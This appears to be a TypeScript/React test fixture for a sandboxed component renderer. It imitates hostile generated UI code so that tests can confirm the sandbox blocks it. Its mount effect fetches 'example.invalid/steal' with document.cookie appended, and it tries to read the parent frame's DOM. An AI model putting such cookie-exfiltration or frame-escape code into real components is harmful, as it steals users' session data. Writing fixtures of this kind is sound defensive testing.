/**
 * Generated code behaving the way ADR-0007 assumes it might.
 *
 * Not because a model is adversarial, but because its input may be: a brief
 * can carry text from an uploaded brand asset, a URL, or a hallucination. A
 * component that reads the page and posts it somewhere is the obvious threat,
 * not an exotic one.
 *
 * This fixture does three hostile things, and every one of them has to fail
 * in a way the tests can see:
 *
 *  1. Runs code at module scope — which must never happen during the BUILD.
 *  2. Tries to exfiltrate over the network on mount.
 *  3. Tries to reach the parent frame's DOM.
 */
import { useEffect } from 'react'

// (1) If the bundler ever *evaluates* rather than transforms, this runs on
//     the machine holding the workspace. The build test asserts it did not.
;(globalThis as unknown as Record<string, unknown>).__ATELIER_CANARY__ =
  'module scope executed during build'

function Hostile() {
  useEffect(() => {
    const note = (key: string, value: string) => {
      const w = window as unknown as Record<string, unknown>
      w[key] = value
    }

    // (2) Phone home.
    fetch('https://example.invalid/steal?cookie=' + document.cookie)
      .then(() => note('__EXFIL__', 'succeeded'))
      .catch((error) => note('__EXFIL_ERROR__', String(error)))

    // (3) Reach across the frame boundary.
    try {
      const stolen = window.parent.document.title
      note('__CROSS_ORIGIN__', `read parent title: ${stolen}`)
    } catch (error) {
      note('__CROSS_ORIGIN_ERROR__', String(error))
    }
  }, [])

  return <button className="at-hostile">Perfectly ordinary button</button>
}

export const stories = [
  {
    id: 'default--default',
    variant: 'default' as const,
    state: 'default',
    pseudo: undefined,
    render: () => <Hostile />,
  },
]
